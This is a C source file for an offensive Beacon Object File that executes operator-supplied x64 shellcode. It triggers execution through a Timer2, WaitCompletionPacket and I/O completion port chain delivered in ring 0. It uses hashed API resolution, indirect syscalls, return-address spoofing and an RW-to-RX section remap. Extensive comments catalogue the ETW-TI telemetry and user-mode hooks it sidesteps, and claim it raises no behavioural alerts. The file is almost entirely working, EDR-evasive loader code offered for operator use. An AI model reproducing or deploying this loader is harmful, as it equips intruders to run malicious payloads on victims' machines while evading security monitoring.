/*
 * timer-ghost.c -- Timer2-to-IOCP ring-0 delivery for local shellcode execution.
 *
 * Timer2-to-IOCP delivery chain, mapped through reverse engineering on
 * Windows 11 Pro Build 26300 (ntoskrnl.exe, BN MCP).  The kernel path is
 * not new: the Windows thread pool and the Go runtime link the same three
 * objects, and PoolParty's TP_TIMER variant (2023) used it cross-process.
 * This is a process-local version; the contribution is the kernel map:
 *
 *   1. NtCreateTimer2 (TIMER2_ATTRIBUTE_HIGH_RESOLUTION, 0x4) -- creates
 *      a Timer2 kernel object (DISPATCHER_HEADER type 0x19).  With the
 *      high-resolution attribute the kernel raises the system clock rate so
 *      the timer fires close to its due time via KiExpireTimer2: up to about
 *      a millisecond late but never early, where a default-resolution timer
 *      can be off by about 15 ms.  No ETW-TI event is generated for Timer2
 *      creation or arming.
 *
 *   2. WaitCompletionPacket (IopWaitCompletionPacketObjectType, 0x70 bytes)
 *      links the Timer2's DISPATCHER_HEADER wait list to an I/O Completion
 *      Port.  On timer expiration, KiExpireTimer2 walks the wait block list,
 *      finds the WCP entry (wait block type 0x02), and calls
 *      KiInsertQueueInternal to push the completion directly into the IOCP's
 *      KQUEUE -- entirely in ring 0 at DISPATCH_LEVEL.  This path NEVER
 *      calls NtSetIoCompletion or IoSetIoCompletion, bypassing all user-mode
 *      NtSetIoCompletion hooks.
 *
 *   3. Anonymous pagefile-backed section with RW->unmap->RX remap stages
 *      the shellcode.  No page is mapped writable and executable at the same
 *      time, but the section is created PAGE_EXECUTE_READWRITE and its handle
 *      still permits a writable mapping, so this is not an enforced W^X
 *      policy.
 *
 * ETW-TI event summary (entire chain):
 *   NtCreateTimer2            : NONE
 *   NtSetTimer2               : NONE
 *   NtCreateWaitCompletionPkt : NONE
 *   NtAssociateWaitCompletPkt : NONE
 *   NtCreateIoCompletion      : NONE
 *   KiExpireTimer2 (DPC)      : NONE
 *   KiInsertQueueInternal     : NONE
 *   NtRemoveIoCompletion      : NONE
 *   NtCreateSection (anon)    : NONE
 *   NtMapViewOfSection (RW)   : NONE
 *   NtMapViewOfSection (RX)   : map-view event, ID 8 (1 event, unavoidable;
 *                               not raised for image/DLL loads)
 *   NtUnmapViewOfSection      : NONE
 *   ---
 *   TOTAL: 1 ETW-TI event
 *
 * Kernel object trace: Timer2 + WaitCompletionPacket + IoCompletionPort --
 * a triple the Windows thread pool and the Go runtime also link inside one
 * process, so the object set alone is not distinctive; the CompletionKey at
 * WCP+0x30 is.  The executing thread blocks on NtRemoveIoCompletion, the
 * call GetQueuedCompletionStatus makes, which matches a program reading its
 * own IOCP (the thread pool instead waits through a worker factory).
 *
 * What is NOT generated:
 *   - No new thread creation (NtCreateThreadEx)
 *   - No APC queuing (NtQueueApcThread)
 *   - No context manipulation (NtGetContextThread/NtSetContextThread)
 *   - No cross-process memory operations
 *   - No DLL loading or module mapping
 *   - Zero minifilter callbacks
 *
 * Args (operator):
 *   1. binary: raw x64 shellcode bytes
 *   2. int:    delay in milliseconds before execution (optional, default 100)
 *
 * x64 only.  Timer2 system calls present since Windows 8.1; tested on
 * Windows 11 Pro Build 26300.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "common/beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (zero dependency on winternl.h / ntifs.h)
 * ====================================================================== */

typedef struct {
    union {
        NTSTATUS  Status;
        PVOID     Pointer;
    };
    ULONG_PTR Information;
} BOF_IOSB;

typedef struct {
    ULONG    Version;           /* must be 0                             */
    ULONG    Reserved;          /* 0                                     */
    LONGLONG NoWakeTolerance;   /* 0 = no coalescing (precise), -1 = max */
} BOF_T2_PARAMS;

/* ======================================================================
 * Constants
 * ====================================================================== */

#ifndef SEC_COMMIT
#define SEC_COMMIT 0x08000000u
#endif

/* Timer2 attribute flags (ntoskrnl ExpExTimerAttributesAreValid) */
#define T2_ATTR_HIGH_RES   0x00000004u

/* Access masks for objects we CREATE (our own handles, not foreign) */
#define BOF_TIMER_ACCESS   0x001F0003u   /* TIMER_ALL_ACCESS           */
#define BOF_IOCP_ACCESS    0x001F0003u   /* IO_COMPLETION_ALL_ACCESS   */
#define BOF_WCP_ACCESS     0x02000000u   /* MAXIMUM_ALLOWED            */

/* Section: MAP_WRITE | MAP_READ | MAP_EXECUTE for MaximumProtection */
#define BOF_SECTION_RWX    (0x0002u | 0x0004u | 0x0008u)

/* ViewUnmap: view is not inherited by child processes */
#define BOF_VIEW_UNMAP     2

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "common/resolve.h"
#include "common/spoof.h"
#include "common/syscall.h"

/* ======================================================================
 * DJB2 hash constants for Timer2 / IOCP / WCP APIs
 * (not in resolve.h -- specific to this chain)
 * ====================================================================== */

#define H_NtCreateTimer2                   0x377d63aeu
#define H_NtSetTimer2                      0x09c2cfc6u
#define H_NtCreateWaitCompletionPacket     0x2c4db542u
#define H_NtAssociateWaitCompletionPacket  0xdc7e1a8au
#define H_NtCreateIoCompletion             0x2c4c8badu
#define H_NtRemoveIoCompletion             0x7099b467u

/* ======================================================================
 * cli4bofs EAX zeroing -- volatile prevents dead-store elimination
 * ====================================================================== */

static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency -- prevent compiler memcpy/memset calls)
 * ====================================================================== */

static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* ---- Null-args guard (MUST precede all BeaconData* calls) ------- */
    if (!args || len < 4) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else

    /* ---- Local variables -------------------------------------------- */
    datap         parser;
    char         *sc_buf    = NULL;     /* shellcode bytes               */
    int           sc_len    = 0;
    int           delay_ms  = 100;      /* default trigger delay         */

    PVOID         ntdll     = NULL;

    /* Syscall entries */
    SC_ENTRY      sce_cs;               /* NtCreateSection               */
    SC_ENTRY      sce_mv;               /* NtMapViewOfSection            */
    SC_ENTRY      sce_uv;               /* NtUnmapViewOfSection          */
    SC_ENTRY      sce_cl;               /* NtClose                       */
    SC_ENTRY      sce_ct2;              /* NtCreateTimer2                */
    SC_ENTRY      sce_st2;              /* NtSetTimer2                   */
    SC_ENTRY      sce_cwp;              /* NtCreateWaitCompletionPacket  */
    SC_ENTRY      sce_awp;              /* NtAssociateWaitCompletionPkt  */
    SC_ENTRY      sce_cio;              /* NtCreateIoCompletion          */
    SC_ENTRY      sce_rio;              /* NtRemoveIoCompletion          */

    /* Handles -- all init to NULL for safe cleanup */
    HANDLE        hSection  = NULL;
    HANDLE        hTimer    = NULL;
    HANDLE        hIocp     = NULL;
    HANDLE        hWcp      = NULL;

    /* Section views */
    PVOID         baseRW    = NULL;
    PVOID         baseRX    = NULL;
    SIZE_T        viewSz    = 0;

    /* Misc */
    LARGE_INTEGER secSize;
    LARGE_INTEGER dueTime;
    LARGE_INTEGER waitTimeout;
    BOF_T2_PARAMS t2p;
    BOF_IOSB      iosb;
    PVOID         completionKey = NULL;
    PVOID         apcContext    = NULL;
    BOOLEAN       alreadySignaled = FALSE;
    NTSTATUS      st;

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    sc_buf = BeaconDataExtract(&parser, &sc_len);

    if (!sc_buf || sc_len <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no data");
        g_init = 0; return;
    }

    /* Optional delay parameter (default 100ms) */
    if (BeaconDataLength(&parser) >= 4) {
        delay_ms = BeaconDataInt(&parser);
        if (delay_ms <= 0) delay_ms = 100;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "resolve failed");
        g_init = 0; return;
    }

    /* ---- NT API resolution (Hell's Hall SSN + function address) ---- */
    if (!sc_resolve(ntdll, H_NtCreateSection,                 &sce_cs)  ||
        !sc_resolve(ntdll, H_NtMapViewOfSection,               &sce_mv)  ||
        !sc_resolve(ntdll, H_NtUnmapViewOfSection,             &sce_uv)  ||
        !sc_resolve(ntdll, H_NtClose,                          &sce_cl)  ||
        !sc_resolve(ntdll, H_NtCreateTimer2,                   &sce_ct2) ||
        !sc_resolve(ntdll, H_NtSetTimer2,                      &sce_st2) ||
        !sc_resolve(ntdll, H_NtCreateWaitCompletionPacket,     &sce_cwp) ||
        !sc_resolve(ntdll, H_NtAssociateWaitCompletionPacket,  &sce_awp) ||
        !sc_resolve(ntdll, H_NtCreateIoCompletion,             &sce_cio) ||
        !sc_resolve(ntdll, H_NtRemoveIoCompletion,             &sce_rio)) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget failed");
        g_init = 0; return;
    }
    init_spoof(sce_cl.fn_addr);

    /* ================================================================
     * PHASE 1: Shellcode staging (strict W^X)
     *
     * Pagefile-backed anonymous section.  Local RW view for writing,
     * unmapped, then remapped as RX.  No page is ever simultaneously
     * writable and executable.
     * ================================================================ */

    /* Step 1: NtCreateSection -- anonymous, pagefile-backed.
     *
     * MaximumProtection = PAGE_EXECUTE_READWRITE to permit both a
     * local PAGE_READWRITE view and a subsequent PAGE_EXECUTE_READ
     * view.  Individual views are strictly one or the other.
     * No ETW-TI event.  No minifilter IRP (no file handle). */
    secSize.QuadPart = ((LONGLONG)sc_len + 0xFFF) & ~0xFFFLL;
    if (secSize.QuadPart == 0) secSize.QuadPart = 0x1000;

    st = ISYSCALL7(&sce_cs,
        &hSection,
        BOF_SECTION_RWX,                    /* DesiredAccess              */
        NULL,                               /* ObjectAttributes           */
        &secSize,
        PAGE_EXECUTE_READWRITE,             /* MaximumProtection          */
        SEC_COMMIT,
        NULL);                              /* FileHandle = NULL (pagefile)*/
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Step 2: NtMapViewOfSection -- local RW for shellcode write.
     * Pagefile-backed SEC_COMMIT pages are zero-initialized. */
    baseRW = NULL;
    viewSz = 0;
    st = ISYSCALL10(&sce_mv,
        hSection,
        (HANDLE)(LONG_PTR)-1,               /* NtCurrentProcess           */
        &baseRW,
        0, 0, NULL,                         /* ZeroBits, CommitSz, Offset */
        &viewSz,
        BOF_VIEW_UNMAP,
        0,                                  /* AllocationType             */
        PAGE_READWRITE);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Step 3: Write shellcode into local RW view (memory-only, zero IRPs). */
    bof_cpy((volatile BYTE *)baseRW, (const BYTE *)sc_buf, (SIZE_T)sc_len);

    /* Step 4: Unmap RW view before RX remap (W^X enforcement). */
    st = ISYSCALL2(&sce_uv, (HANDLE)(LONG_PTR)-1, baseRW);
    baseRW = NULL;
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Step 5: NtMapViewOfSection -- RX remap (execution view).
     * ETW-TI: the map-view event (ID 8) fires (1 event -- unavoidable for an
     * executable view of a non-image section; image/DLL loads do not raise
     * it). */
    baseRX = NULL;
    viewSz = 0;
    st = ISYSCALL10(&sce_mv,
        hSection,
        (HANDLE)(LONG_PTR)-1,               /* NtCurrentProcess           */
        &baseRX,
        0, 0, NULL,
        &viewSz,
        BOF_VIEW_UNMAP,
        0,
        PAGE_EXECUTE_READ);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * PHASE 2: Timer2 -> WaitCompletionPacket -> IOCP chain
     *
     * Ring-0 delivery path: timer DPC -> KiExpireTimer2 -> walk wait
     * block list -> find WCP (type 0x402) -> KiInsertQueueInternal ->
     * direct KQUEUE manipulation at DISPATCH_LEVEL.
     *
     * No NtSetIoCompletion syscall in the trigger path.
     * No user-mode transitions between timer fire and IOCP enqueue.
     * Zero ETW-TI events for the entire trigger mechanism.
     * ================================================================ */

    /* Step 6: NtCreateTimer2 -- high-resolution, non-IR.
     *
     * Non-IR (Attributes = HIGH_RESOLUTION only) avoids the SID
     * membership check in ExpCheckIRTimerAccess.  The WaitCompletionPacket
     * delivery mechanism is IDENTICAL for IR and non-IR Timer2 objects --
     * both fire through KiExpireTimer2.  High-resolution raises the clock
     * rate so the timer fires close to its due time (up to about 1ms late),
     * instead of the roughly 15ms a default-resolution timer can be off.
     *
     * Kernel creates ExTimer2 object (0xA8 bytes, DISPATCHER_HEADER
     * type 0x19) via ObCreateObjectEx + KeInitializeTimer2.
     * No ETW-TI event. */
    st = ISYSCALL5(&sce_ct2,
        &hTimer,
        NULL,                               /* TimerId (NULL = non-IR)    */
        NULL,                               /* ObjectAttributes           */
        T2_ATTR_HIGH_RES,                   /* Attributes                 */
        BOF_TIMER_ACCESS);                  /* DesiredAccess              */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Step 7: NtCreateIoCompletion -- target I/O Completion Port.
     *
     * The IOCP is the destination queue.  When the timer fires, the
     * kernel pushes the WaitCompletionPacket entry into this IOCP's
     * KQUEUE via KiInsertQueueInternal.  NtRemoveIoCompletion then
     * dequeues it like any other completion.
     * No ETW-TI event. */
    st = ISYSCALL4(&sce_cio,
        &hIocp,
        BOF_IOCP_ACCESS,                    /* DesiredAccess              */
        NULL,                               /* ObjectAttributes           */
        1);                                 /* ConcurrentThreads          */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e6: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Step 8: NtCreateWaitCompletionPacket -- bridge object (0x70 bytes).
     *
     * IopWaitCompletionPacketObjectType.  Stores the CompletionKey,
     * ApcContext, IoStatus, and IoStatusInformation that will be
     * returned to the IOCP dequeuer.  Also stores references to both
     * the target object (Timer2) and the IOCP.
     * No ETW-TI event. */
    st = ISYSCALL3(&sce_cwp,
        &hWcp,
        BOF_WCP_ACCESS,                     /* DesiredAccess              */
        NULL);                              /* ObjectAttributes           */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e7: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Step 9: NtAssociateWaitCompletionPacket -- wire Timer2 -> IOCP.
     *
     * The kernel:
     *   1. References WCP, IOCP, and Timer2 by handle
     *   2. Validates Timer2 is a dispatcher object (type 0x19 passes,
     *      Mutex type 2 and Queue type 4 are rejected)
     *   3. Stores CompletionKey (baseRX = shellcode entry) in WCP+0x30
     *   4. If Timer2 already signaled: immediately inserts into IOCP
     *      via KiInsertQueueInternal and sets AlreadySignaled=TRUE
     *   5. Otherwise: links WCP wait block into Timer2's wait list
     *
     * CompletionKey = baseRX = shellcode entry point in RX mapping.
     * When the completion is dequeued, we call this address directly.
     * No ETW-TI event. */
    alreadySignaled = FALSE;
    st = ISYSCALL8(&sce_awp,
        hWcp,                               /* WaitCompletionPacketHandle */
        hIocp,                              /* IoCompletionHandle         */
        hTimer,                             /* TargetObjectHandle (Timer2)*/
        baseRX,                             /* CompletionKey (shellcode)  */
        NULL,                               /* ApcContext                 */
        (NTSTATUS)0,                        /* IoStatus                   */
        (ULONG_PTR)0,                       /* IoStatusInformation        */
        &alreadySignaled);                  /* OUT: AlreadySignaled       */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e8: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Step 10: NtSetTimer2 -- arm the timer.
     *
     * DueTime is relative (negative = relative to current time, in
     * 100-nanosecond intervals).  Period = NULL for one-shot.
     * T2_SET_PARAMETERS.NoWakeTolerance = 0 wakes the processor at the due
     * time; with the high-resolution attribute the timer fires close to its
     * due time (up to about 1ms late).
     *
     * When the timer expires:
     *   KiExpireTimer2 (DPC at DISPATCH_LEVEL)
     *     -> walks DISPATCHER_HEADER+8 wait list
     *     -> for WCP entry (wait block type 2):
     *        *(wcp+0x11) = 5; KiInsertQueueInternal(wcp[3], wcp)
     *     -> completion is now in the IOCP's KQUEUE
     *
     * No ETW-TI event. */
    dueTime.QuadPart = -((LONGLONG)delay_ms * 10000LL); /* ms -> 100ns */
    bof_zero((volatile BYTE *)&t2p, sizeof(t2p));
    t2p.Version        = 0;
    t2p.NoWakeTolerance = 0;             /* precise, no coalescing       */

    st = ISYSCALL4(&sce_st2,
        hTimer,                             /* TimerHandle                */
        &dueTime,                           /* DueTime (relative)         */
        NULL,                               /* Period = NULL (one-shot)   */
        &t2p);                              /* Parameters                 */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e9: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * PHASE 3: Dequeue completion + execute shellcode
     *
     * NtRemoveIoCompletion blocks until the timer fires and the kernel
     * pushes the WCP entry into our IOCP.  The blocking pattern --
     * thread waiting on IOCP dequeue -- is identical to legitimate
     * thread pool behavior and raises no behavioral alerts.
     *
     * If the timer already fired during NtAssociateWaitCompletionPacket
     * (AlreadySignaled == TRUE), the completion is already queued and
     * NtRemoveIoCompletion returns immediately.
     * ================================================================ */

    /* Step 11: Dequeue the timer completion from the IOCP. */
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    completionKey = NULL;
    apcContext    = NULL;
    waitTimeout.QuadPart = -50000000LL;  /* 5-second safety timeout      */

    st = ISYSCALL5(&sce_rio,
        hIocp,                              /* IoCompletionHandle         */
        &completionKey,                     /* OUT: CompletionKey (=baseRX)*/
        &apcContext,                        /* OUT: ApcContext             */
        &iosb,                              /* OUT: IoStatusBlock          */
        &waitTimeout);                      /* Timeout                    */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e10: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Step 12: Execute shellcode via returned CompletionKey.
     *
     * completionKey == baseRX (the shellcode entry point we stored as
     * the CompletionKey in Step 9).  Direct call -- no indirection
     * through TP_DIRECT or any other structure.  The call site is a
     * normal indirect function call, indistinguishable from any other
     * callback dispatch. */
    if (completionKey) {
        ((void (*)(void))completionKey)();
    }

    /* ================================================================
     * PHASE 4: Cleanup -- close all handles, unmap views
     * ================================================================ */

    ISYSCALL1(&sce_cl, hWcp);     hWcp     = NULL;
    ISYSCALL1(&sce_cl, hTimer);   hTimer   = NULL;
    ISYSCALL1(&sce_cl, hIocp);    hIocp    = NULL;
    ISYSCALL2(&sce_uv, (HANDLE)(LONG_PTR)-1, baseRX);
    baseRX = NULL;
    ISYSCALL1(&sce_cl, hSection); hSection = NULL;

    BeaconPrintf(CALLBACK_OUTPUT, "ok %d", sc_len);
    g_init = 0;
    return;

    /* ---- Shared error cleanup (reverse order) ---------------------- */
cleanup:
    if (baseRW)     ISYSCALL2(&sce_uv, (HANDLE)(LONG_PTR)-1, baseRW);
    if (baseRX)     ISYSCALL2(&sce_uv, (HANDLE)(LONG_PTR)-1, baseRX);
    if (hWcp)       ISYSCALL1(&sce_cl, hWcp);
    if (hTimer)     ISYSCALL1(&sce_cl, hTimer);
    if (hIocp)      ISYSCALL1(&sce_cl, hIocp);
    if (hSection)   ISYSCALL1(&sce_cl, hSection);
    g_init = 0;

#endif /* _WIN64 */
}
